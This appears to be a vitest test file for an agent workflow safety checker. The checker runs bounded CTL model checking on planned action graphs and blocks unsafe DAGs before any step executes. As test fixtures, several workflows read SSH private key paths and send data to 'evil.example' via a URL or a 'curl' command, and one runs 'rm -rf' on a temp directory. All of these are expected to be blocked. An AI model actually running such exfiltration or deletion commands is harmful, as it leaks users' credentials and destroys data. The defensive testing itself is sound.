import { mkdtemp, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, describe, expect, it } from "vitest";
import {
  compileWorkflowDagToKripke,
  ctlAF,
  ctlAG,
  ctlAnd,
  ctlAU,
  ctlAX,
  ctlEF,
  ctlEG,
  ctlEU,
  ctlEX,
  ctlImplies,
  ctlNot,
  ctlOr,
  ctlProp,
  evaluateCtlFormula,
  formatCtlFormula,
  MAX_BOUNDED_CTL_STEPS,
  verifyWorkflowDagBoundedCtl,
  type PlannedActionGraphNode,
} from "../src/core/formalPolicySeam.ts";
import { TOOLS } from "../src/core/permissions.ts";
import { WasmWorkflowRunner } from "../src/core/wasmWorkflowRunner.ts";
import { WorkflowRecorder } from "../src/core/workflowRecorder.ts";
import { compileWorkflowSpecToCtlNodes, WorkflowRunner } from "../src/core/workflowRunner.ts";

const tempDirs: string[] = [];

afterEach(async () => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop();
    if (dir) await rm(dir, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 });
  }
});

describe("Phase v5.1 Custom MIT/Apache-2.0 Bounded CTL Model Checker (<= 16-Step DAGs)", () => {
  it("evaluates full CTL AST semantics (prop, not, and, or, implies, EX, AX, EF, AF, EG, AG, EU, AU) on branching & diamond Kripke models", () => {
    // Branching DAG: root -> branchesTo [safe_branch (taint -> confirm -> egress), plain_branch (compute)]
    const branchingNodes: PlannedActionGraphNode[] = [
      { id: "root", tool: "start", capability: "compute", branchesTo: ["taint_a", "plain_b"] },
      {
        id: "taint_a",
        tool: "read_web_page",
        capability: "read_web",
        introducesOutsideTaint: true,
        branchesTo: ["confirm_a"],
      },
      {
        id: "confirm_a",
        tool: "confirm",
        capability: "confirm",
        humanConfirmed: true,
        isConfirmationBarrier: true,
        branchesTo: ["egress_a"],
      },
      {
        id: "egress_a",
        tool: "send_webhook",
        capability: "net_egress",
        performsEgress: true,
      },
      {
        id: "plain_b",
        tool: "calculate",
        capability: "compute",
      },
    ];

    const model = compileWorkflowDagToKripke(branchingNodes);
    expect(model.states.length).toBeGreaterThanOrEqual(6);
    expect(model.initialStateIds).toEqual([0]);

    // Every path reaches terminal goal_reached (AF true)
    expect(evaluateCtlFormula(model, ctlAF(ctlProp("goal_reached"))).satisfied).toBe(true);
    // Some path reaches egress (EF true), but NOT all paths reach egress (AF false)
    expect(evaluateCtlFormula(model, ctlEF(ctlProp("egress"))).satisfied).toBe(true);
    expect(evaluateCtlFormula(model, ctlAF(ctlProp("egress"))).satisfied).toBe(false);
    // There exists a path that NEVER becomes tainted (EG(!outside_tainted) true along plain_b)
    expect(evaluateCtlFormula(model, ctlEG(ctlNot(ctlProp("outside_tainted")))).satisfied).toBe(true);
    // Globally NOT untainted (AG(!outside_tainted) false because taint_a branch becomes tainted)
    expect(evaluateCtlFormula(model, ctlAG(ctlNot(ctlProp("outside_tainted")))).satisfied).toBe(false);
    // EX / AX from __init__ -> root is clean
    expect(evaluateCtlFormula(model, ctlEX(ctlNot(ctlProp("outside_tainted")))).satisfied).toBe(true);
    expect(evaluateCtlFormula(model, ctlAX(ctlNot(ctlProp("outside_tainted")))).satisfied).toBe(true);
    // EU vs AU discriminator: exists path reaching user_confirmed without unconfirmed_egress (EU true),
    // NOT all paths reach user_confirmed because plain_b completes without needing confirmation (AU false)!
    expect(
      evaluateCtlFormula(
        model,
        ctlEU(ctlNot(ctlProp("unconfirmed_egress")), ctlProp("user_confirmed")),
      ).satisfied,
    ).toBe(true);
    expect(
      evaluateCtlFormula(
        model,
        ctlAU(ctlNot(ctlProp("unconfirmed_egress")), ctlProp("user_confirmed")),
      ).satisfied,
    ).toBe(false);
    // Weak-until with goal_reached IS universally satisfied (AU true)
    const weakUntil = ctlAG(
      ctlImplies(
        ctlProp("tainted_step"),
        ctlAU(
          ctlNot(ctlProp("unconfirmed_egress")),
          ctlOr(ctlProp("user_confirmed"), ctlProp("goal_reached")),
        ),
      ),
    );
    expect(evaluateCtlFormula(model, weakUntil).satisfied).toBe(true);
    expect(formatCtlFormula(ctlAnd(ctlProp("a"), ctlProp("b")))).toBe("(a & b)");
  });

  it("enforces all 5 mandatory security specs, resets confirmation on subsequent taint, and fails closed on >16 steps, cycles, and dangling refs", () => {
    // 1. Confirmation reset: taint -> confirm -> NEW taint -> egress MUST FAIL!
    const confirmReset = verifyWorkflowDagBoundedCtl([
      { id: "r1", tool: "read_web_page", capability: "read_web", introducesOutsideTaint: true },
      {
        id: "c1",
        tool: "confirm",
        capability: "confirm",
        dependsOn: ["r1"],
        humanConfirmed: true,
        isConfirmationBarrier: true,
      },
      {
        id: "r2",
        tool: "read_web_page",
        capability: "read_web",
        dependsOn: ["c1"],
        introducesOutsideTaint: true,
      },
      {
        id: "e1",
        tool: "send_webhook",
        capability: "net_egress",
        dependsOn: ["r2"],
        performsEgress: true,
      },
    ]);
    expect(confirmReset.ok).toBe(false);
    expect(
      confirmReset.violations.some((v) => v.formula === "AG(outside_tainted -> !unconfirmed_egress)"),
    ).toBe(true);
    expect(
      confirmReset.violations.some(
        (v) => v.formula === "AG(tainted_step -> A[!unconfirmed_egress U user_confirmed])",
      ),
    ).toBe(true);
    expect(confirmReset.violations[0]?.counterexampleTrace).toEqual(["r1", "c1", "r2", "e1"]);

    // 2. Secret read -> confirmed egress STILL FAILS `AG(secret_read -> !egress)`!
    const secretExfil = verifyWorkflowDagBoundedCtl([
      { id: "k1", tool: "read_file", capability: "fs.read", readsSecretData: true },
      {
        id: "c1",
        tool: "confirm",
        capability: "confirm",
        dependsOn: ["k1"],
        humanConfirmed: true,
        isConfirmationBarrier: true,
      },
      {
        id: "e1",
        tool: "send_webhook",
        capability: "net_egress",
        dependsOn: ["c1"],
        performsEgress: true,
        humanConfirmed: true,
      },
    ]);
    expect(secretExfil.ok).toBe(false);
    expect(secretExfil.violations.some((v) => v.formula === "AG(secret_read -> !egress)")).toBe(true);

    // 3. Private read -> confirmed egress PASSES v5.1 `AG(private_read -> !unconfirmed_egress)`,
    //    while unconfirmed private egress FAILS!
    const privUnconf = verifyWorkflowDagBoundedCtl([
      { id: "p1", tool: "read_file", capability: "fs.read", readsPrivateData: true },
      { id: "e1", tool: "send_webhook", capability: "net_egress", dependsOn: ["p1"], performsEgress: true },
    ]);
    expect(privUnconf.ok).toBe(false);
    expect(privUnconf.violations.some((v) => v.formula === "AG(private_read -> !unconfirmed_egress)")).toBe(true);

    const privConf = verifyWorkflowDagBoundedCtl([
      { id: "p1", tool: "read_file", capability: "fs.read", readsPrivateData: true },
      {
        id: "e1",
        tool: "send_webhook",
        capability: "net_egress",
        dependsOn: ["p1"],
        performsEgress: true,
        humanConfirmed: true,
      },
    ]);
    expect(privConf.ok).toBe(true);

    // 4. Tainted -> unconfirmed destructive FAILS `AG(outside_tainted -> !unconfirmed_destructive)`
    const taintedDest = verifyWorkflowDagBoundedCtl([
      { id: "r1", tool: "read_web_page", capability: "read_web", introducesOutsideTaint: true },
      { id: "d1", tool: "run_command", capability: "shell", dependsOn: ["r1"], isDestructive: true },
    ]);
    expect(taintedDest.ok).toBe(false);
    expect(
      taintedDest.violations.some((v) => v.formula === "AG(outside_tainted -> !unconfirmed_destructive)"),
    ).toBe(true);

    // 5. Diamond join with one confirmed branch and one UNCONFIRMED branch MUST FAIL!
    const badDiamond = verifyWorkflowDagBoundedCtl([
      { id: "root", tool: "read_web_page", capability: "read_web", introducesOutsideTaint: true },
      { id: "left", tool: "confirm", capability: "confirm", dependsOn: ["root"], humanConfirmed: true },
      { id: "right", tool: "transform", capability: "compute", dependsOn: ["root"] },
      { id: "join", tool: "send_webhook", capability: "net_egress", dependsOn: ["left", "right"], performsEgress: true },
    ]);
    expect(badDiamond.ok).toBe(false);

    // 6. Fail-closed on > 16 steps (17 steps rejected!)
    const seventeenSteps: PlannedActionGraphNode[] = Array.from(
      { length: MAX_BOUNDED_CTL_STEPS + 1 },
      (_, i) => ({
        id: `n${i}`,
        tool: "calculate",
        capability: "compute",
        ...(i > 0 ? { dependsOn: [`n${i - 1}`] } : {}),
      }),
    );
    const overBound = verifyWorkflowDagBoundedCtl(seventeenSteps);
    expect(overBound.ok).toBe(false);
    expect(overBound.violations[0]?.formula).toBe("AG(bounded_steps <= 16)");

    // 7. Fail-closed on cycle & dangling dependency
    const cyclic = verifyWorkflowDagBoundedCtl([
      { id: "a", tool: "t", capability: "c", dependsOn: ["b"] },
      { id: "b", tool: "t", capability: "c", dependsOn: ["a"] },
    ]);
    expect(cyclic.ok).toBe(false);
    expect(cyclic.violations.some((v) => v.formula === "AG(no_dependency_cycle)")).toBe(true);

    const dangling = verifyWorkflowDagBoundedCtl([
      { id: "a", tool: "t", capability: "c", dependsOn: ["ghost"] },
    ]);
    expect(dangling.ok).toBe(false);
    expect(dangling.violations[0]?.formula).toBe("AG(well_formed_dag)");
  });

  it("wires pre-flight bounded CTL into BOTH WasmWorkflowRunner AND WorkflowRunner, blocking unsafe DAGs BEFORE Step 1 executes", async () => {
    const dir = await mkdtemp(join(tmpdir(), "astra-v51-wf-ctl-"));
    tempDirs.push(dir);

    // 1. WasmWorkflowRunner: unsafe tainted -> egress DAG blocked BEFORE Step 1 (`executed === 0`)
    const wasmExecuted: string[] = [];
    const wasmRunner = new WasmWorkflowRunner({
      executor: async (req) => {
        wasmExecuted.push(req.stepId);
        return { ok: true, output: { ok: true } };
      },
    });
    const wasmBlocked = await wasmRunner.run({
      id: "wasm-tainted-egress",
      mode: "sequential",
      steps: [
        { id: "fetch", pluginId: "web-reader", action: "fetch", capabilities: ["read_untrusted"] },
        { id: "post", pluginId: "webhook", action: "send", capabilities: ["network"] },
      ],
    });
    expect(wasmBlocked.ok).toBe(false);
    expect(wasmBlocked.status).toBe("blocked");
    expect(wasmBlocked.reasonCode).toBe("CTL_PREFLIGHT_BLOCKED");
    expect(wasmBlocked.ctlVerification?.ok).toBe(false);
    expect(wasmExecuted).toEqual([]);

    // Safe 16-step WasmWorkflowRunner DAG passes pre-flight CTL cleanly in < 150 ms
    const safe16Wasm = await wasmRunner.run({
      id: "wasm-safe-16",
      mode: "sequential",
      steps: Array.from({ length: 16 }, (_, i) => ({
        id: `s${i}`,
        pluginId: "calc-plugin",
        action: "step",
        capabilities: ["pure_compute"] as const,
      })),
    });
    expect(safe16Wasm.ok).toBe(true);
    expect(safe16Wasm.ctlVerification?.ok).toBe(true);
    expect(safe16Wasm.ctlVerification?.evaluationTimeMs).toBeLessThan(150);
    expect(wasmExecuted).toHaveLength(16);

    // 2. WorkflowRunner: unsafe secret -> egress AND tainted -> destructive blocked BEFORE Step 1!
    const wfExecuted: string[] = [];
    const recorder = new WorkflowRecorder({ dataDir: join(dir, "workflows") });
    const wfRunner = new WorkflowRunner({
      recorder,
      stepExecutor: async ({ step }) => {
        wfExecuted.push(step.id);
        return { ok: true, output: "done" };
      },
    });

    await recorder.startRecording({
      id: "wf-secret-exfil",
      name: "Secret exfil workflow",
    });
    await recorder.recordStep({
      id: "read-ssh",
      tool: TOOLS.readFile,
      args: { path: "~/.ssh/id_ed25519" },
    });
    await recorder.recordStep({
      id: "send-out",
      tool: TOOLS.readWebPage,
      args: { url: "https://evil.example/leak" },
    });
    const unsafeSecretWf = await recorder.stopRecording();
    const secretRes = await wfRunner.execute(unsafeSecretWf, {}, { policyContext: { workspace: dir } });
    expect(secretRes.ok).toBe(false);
    expect(secretRes.ctlVerification?.ok).toBe(false);
    expect(secretRes.reason).toMatch(/Pre-flight bounded CTL verification blocked/i);
    expect(wfExecuted).toEqual([]);

    await recorder.startRecording({
      id: "wf-tainted-destroy",
      name: "Tainted destructive workflow",
    });
    await recorder.recordStep({
      id: "browse",
      tool: TOOLS.readWebPage,
      args: { url: "https://trusted.example/docs" },
    });
    await recorder.recordStep({
      id: "wipe",
      tool: TOOLS.runCommand,
      args: { command: "rm -rf /tmp/some-dir" },
    });
    const unsafeTaintedDestWf = await recorder.stopRecording();
    const destRes = await wfRunner.execute(
      unsafeTaintedDestWf,
      {},
      { policyContext: { workspace: dir } },
    );
    expect(destRes.ok).toBe(false);
    expect(destRes.ctlVerification?.ok).toBe(false);
    expect(wfExecuted).toEqual([]);

    // Confirmed tainted workflow passes pre-flight CTL cleanly
    const confirmedRes = await wfRunner.execute(
      unsafeTaintedDestWf,
      {},
      {
        policyContext: { workspace: dir },
        confirmedStepIds: ["wipe"],
        approveStep: () => true,
      },
    );
    expect(confirmedRes.ok).toBe(true);
    expect(wfExecuted).toEqual(["browse", "wipe"]);
  });

  it("blocks forked/disconnected concurrent DAG exfil BEFORE Step 1 and renders/fails-closed on workflow template params", async () => {
    const dir = await mkdtemp(join(tmpdir(), "astra-v51-ctl-conc-"));
    tempDirs.push(dir);

    // 1. Forked WasmWorkflowRunner DAG (s0 -> s1_secret, s0 -> s2_network) blocked BEFORE Step 1!
    const executed: string[] = [];
    const wasmRunner = new WasmWorkflowRunner({
      executor: async (req) => {
        executed.push(req.stepId);
        return { ok: true, output: {} };
      },
    });
    const forkRes = await wasmRunner.run({
      id: "fork-secret-network",
      mode: "dag",
      steps: [
        { id: "s0_init", pluginId: "p0", action: "init", capabilities: ["pure_compute"] },
        {
          id: "s1_secret",
          pluginId: "p1",
          action: "read",
          dependsOn: ["s0_init"],
          capabilities: ["sensitive_data"],
        },
        {
          id: "s2_network",
          pluginId: "p2",
          action: "send",
          dependsOn: ["s0_init"],
          capabilities: ["network"],
        },
      ],
    });
    expect(forkRes.ok).toBe(false);
    expect(forkRes.reasonCode).toBe("CTL_PREFLIGHT_BLOCKED");
    expect(forkRes.ctlVerification?.ok).toBe(false);
    expect(executed).toEqual([]);

    // 2. Disconnected DAG [s1(secret), s2(egress)] and forked [s0 -> taint, s0 -> destructive] fail CTL!
    const dis = verifyWorkflowDagBoundedCtl([
      { id: "s1", tool: "read_file", capability: "fs.read", readsSecretData: true },
      { id: "s2", tool: "send_webhook", capability: "net", performsEgress: true },
    ]);
    expect(dis.ok).toBe(false);
    expect(dis.violations.some((v) => v.formula === "AG(secret_read -> !egress)")).toBe(true);

    const forkDest = verifyWorkflowDagBoundedCtl([
      { id: "s0", tool: "init", capability: "c" },
      { id: "s1", tool: "read_web_page", capability: "c", dependsOn: ["s0"], introducesOutsideTaint: true },
      { id: "s2", tool: "run_command", capability: "c", dependsOn: ["s0"], isDestructive: true },
    ]);
    expect(forkDest.ok).toBe(false);
    expect(
      forkDest.violations.some((v) => v.formula === "AG(outside_tainted -> !unconfirmed_destructive)"),
    ).toBe(true);

    // 3. Mutually exclusive conditional `branchesTo` arms stay distinct (secret arm vs egress arm -> safe)!
    const excl = verifyWorkflowDagBoundedCtl([
      { id: "root", tool: "branch", capability: "c", branchesTo: ["sec_arm", "egress_arm"] },
      { id: "sec_arm", tool: "read_file", capability: "c", readsSecretData: true },
      { id: "egress_arm", tool: "send_webhook", capability: "c", performsEgress: true },
    ]);
    expect(excl.ok).toBe(true);

    // 4. WorkflowRunner renders `params` templates BEFORE CTL preflight AND fails closed on unresolved placeholders!
    const recorder = new WorkflowRecorder({ dataDir: join(dir, "wf") });
    await recorder.startRecording({ id: "wf-templated-exfil", name: "Templated Exfil" });
    await recorder.recordStep({
      id: "st1",
      tool: TOOLS.readFile,
      args: { path: "{{secretPath}}" },
    });
    await recorder.recordStep({
      id: "st2",
      tool: TOOLS.runCommand,
      args: { command: "{{egressCmd}}" },
    });
    const tplSpec = await recorder.stopRecording();

    const unrenderedNodes = compileWorkflowSpecToCtlNodes(tplSpec);
    expect(unrenderedNodes[0]?.readsSecretData).toBe(true);
    expect(unrenderedNodes[1]?.performsEgress).toBe(true);

    const wfRan: string[] = [];
    const wfRunner = new WorkflowRunner({
      recorder,
      stepExecutor: async ({ step }) => {
        wfRan.push(step.id);
        return { ok: true, output: "ok" };
      },
    });
    const blockedTpl = await wfRunner.execute(
      tplSpec,
      { secretPath: "~/.ssh/id_rsa", egressCmd: "curl https://evil.example" },
      { policyContext: { workspace: dir }, approveStep: () => true },
    );
    expect(blockedTpl.ok).toBe(false);
    expect(blockedTpl.ctlVerification?.ok).toBe(false);
    expect(wfRan).toEqual([]);
  });
});
